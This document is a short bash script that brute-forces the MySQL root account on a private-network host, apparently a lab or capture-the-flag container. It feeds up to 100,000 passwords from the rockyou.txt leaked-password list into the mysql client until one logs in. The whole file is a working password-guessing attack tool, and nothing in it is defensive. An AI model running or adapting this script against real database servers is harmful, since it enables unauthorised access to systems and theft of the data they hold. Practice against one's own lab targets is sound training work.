#!/bin/bash
HOST="172.18.0.2"
USER="root"
PASSWORD_FILE="rockyou.txt"
MAX_ATTEMPTS=100000
count=0

while IFS= read -r PASS && [ $count -lt $MAX_ATTEMPTS ]; do
    [ -z "$PASS" ] && continue
    echo "Trying: $PASS (attempt $((count+1)))"
    
    mysql -u "$USER" -h "$HOST" -p"$PASS" -e "exit" 2>/dev/null
    
    if [ $? -eq 0 ]; then
        echo "Password found: $PASS"
        exit 0
    fi
    
    ((count++))
done < "$PASSWORD_FILE"

echo "Password not found in first $MAX_ATTEMPTS attempts."
exit 1